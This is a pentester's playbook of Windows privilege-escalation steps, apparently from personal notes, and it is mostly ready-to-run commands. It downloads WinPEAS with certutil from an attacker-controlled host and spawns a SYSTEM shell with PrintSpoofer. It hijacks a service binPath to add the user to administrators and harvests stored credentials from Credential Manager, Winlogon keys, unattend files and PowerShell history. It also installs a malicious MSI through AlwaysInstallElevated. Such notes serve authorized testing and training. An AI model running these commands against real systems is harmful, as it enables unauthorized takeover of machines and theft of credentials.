# 🪟 Playbook: Windows Privilege Escalation

> A chronological step-by-step methodology to escalate from a low-privilege shell to `System` or `Administrator` on Windows.

---

## Step 1: Automated Triage

Run automated tools immediately to find the misconfigurations. 

1. **Upload `WinPEAS` and `Seatbelt`:**
   ```powershell
   # On target:
   certutil -urlcache -f http://<ATTACKER>/winPEASx64.exe winPEAS.exe
   .\winPEAS.exe > peas.txt
   ```
2. **Review Output:** Search for red highlights, Unquoted Service Paths, and user privileges.

---

## Step 2: User Rights & Privileges (Token Abuse)

Check exactly what permissions your user holds:
```cmd
whoami /priv
whoami /groups
```

### The "Potato" Privileges
If you have `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`, you can escalate to SYSTEM immediately using "Potato" exploits (PrintSpoofer, RoguePotato, GodPotato).
```cmd
# Example using PrintSpoofer:
PrintSpoofer.exe -i -c cmd
```

### The Backup Privileges
If you have `SeBackupPrivilege` and `SeRestorePrivilege`, you can dump the SAM database and reading NTDS.dit.

### Administrator Groups
Check if you are in the local `Administrators` group but running in a medium-integrity context (UAC). You will need a **UAC Bypass**.

---

## Step 3: Service Misconfigurations

Windows Services run as SYSTEM. If you can hijack a service, you win.

### 1. Unquoted Service Paths
If a service path has spaces and no quotes (e.g., `C:\Program Files\App\service.exe`), you can drop a malicious `Program.exe` in `C:\` to hijack the execution.

### 2. Writable Service Executable
If you can overwrite the actual binary the service runs, replace it with your payload and restart the service.

### 3. Weak Service Permissions (registry/config)
Can you modify the service configuration (`binPath`)?
```cmd
sc config "VulnerableService" binpath= "cmd.exe /k net localgroup administrators user /add"
sc stop "VulnerableService"
sc start "VulnerableService"
```

---

## Step 4: Stored Credentials

Windows loves to store passwords everywhere.

### 1. Windows Vault / Credential Manager
```cmd
cmdkey /list
# If you find stored creds, run a process as that user:
runas /savecred /user:Administrator cmd.exe
```

### 2. AutoLogon Registry Keys
Check if the machine is set to login automatically (often stores plain text passwords).
```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

### 3. Configuration & Unattend Files
Look for leftover deployment scripts containing Administrator passwords.
```cmd
type C:\Windows\Panther\Unattend.xml
type C:\Windows\SysWOW64\Sysprep\unattend.xml
```

### 4. PowerShell History
Check what the user has been typing:
```powershell
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

---

## Step 5: AlwaysInstallElevated

If `AlwaysInstallElevated` is enabled in the registry, ANY user can run `.msi` installers with SYSTEM privileges.

```cmd
# Check if enabled:
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

If it returns `0x1` for both, use MSFvenom to generate an MSI payload and install it:
```cmd
# On execution, the shell will run as SYSTEM!
msiexec /quiet /qn /i shell.msi
```

---

> 📖 **Deep Dive:** [[Windows PrivEsc Checklist|Pentest-Notes-Windows-Privilege-Escalation-Privilege-Escalation-Checklist]] · [[Living Off The Land|Pentest-Notes-Windows-Privilege-Escalation-Living-Off-The-Land]] · [[UAC Bypass|Pentest-Notes-Windows-Privilege-Escalation-User-Account-Control-Uac-Bypass]]
